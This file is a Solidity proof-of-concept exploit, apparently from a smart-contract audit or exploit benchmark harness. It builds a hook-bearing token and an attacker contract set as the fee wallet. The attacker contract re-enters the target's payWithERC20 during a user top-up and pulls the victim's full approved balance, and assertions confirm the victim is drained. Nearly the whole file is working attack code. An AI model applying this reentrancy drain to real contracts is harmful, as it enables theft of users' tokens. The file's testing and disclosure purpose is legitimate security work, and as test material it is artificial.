// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IHookReceiver_9004_L08_r1 {
    function onTokenTransfer(address from, uint256 amount) external;
}

interface IPay_9004_L08_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract HookToken_9004_L08_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        require(balanceOf[msg.sender] >= amt, "bal");
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        require(balanceOf[from] >= amt, "bal");
        require(allowance[from][msg.sender] >= amt, "allow");
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        allowance[from][msg.sender] -= amt;
        if (to.code.length > 0) {
            IHookReceiver_9004_L08_r1(to).onTokenTransfer(from, amt);
        }
        return true;
    }
}

contract AttackerHook_9004_L08_r1 is IHookReceiver_9004_L08_r1 {
    address public blueprint;
    HookToken_9004_L08_r1 public token;
    address public victim;
    uint256 public extra;
    bool public armed;

    constructor(address _bp, HookToken_9004_L08_r1 _t) {
        blueprint = _bp;
        token = _t;
    }

    function arm(address _victim, uint256 _extra) external {
        victim = _victim;
        extra = _extra;
        armed = true;
    }

    function onTokenTransfer(address, uint256) external override {
        if (armed) {
            armed = false;
            IPay_9004_L08_r1(blueprint).payWithERC20(address(token), extra, victim, address(this));
        }
    }
}

contract Exploit_9004_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        HookToken_9004_L08_r1 tok = new HookToken_9004_L08_r1();
        AttackerHook_9004_L08_r1 hook = new AttackerHook_9004_L08_r1(address(blueprint), tok);
        address victim = address(0xBEEF);

        blueprint.addPaymentAddress(address(tok));
        blueprint.setFeeCollectionWalletAddress(address(hook));

        tok.mint(victim, 1000e18);
        vm.prank(victim);
        tok.approve(address(blueprint), 1000e18);

        _victim(victim);
        _attacker(address(hook));
        _protocol(address(blueprint));
        _measureToken(address(tok));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        hook.arm(victim, 900e18);

        vm.prank(victim);
        blueprint.userTopUp(address(tok), 100e18);

        assertEq(tok.balanceOf(victim), 0, "victim not drained");
        assertEq(tok.balanceOf(address(hook)), 1000e18, "attacker did not gain");
    }
}
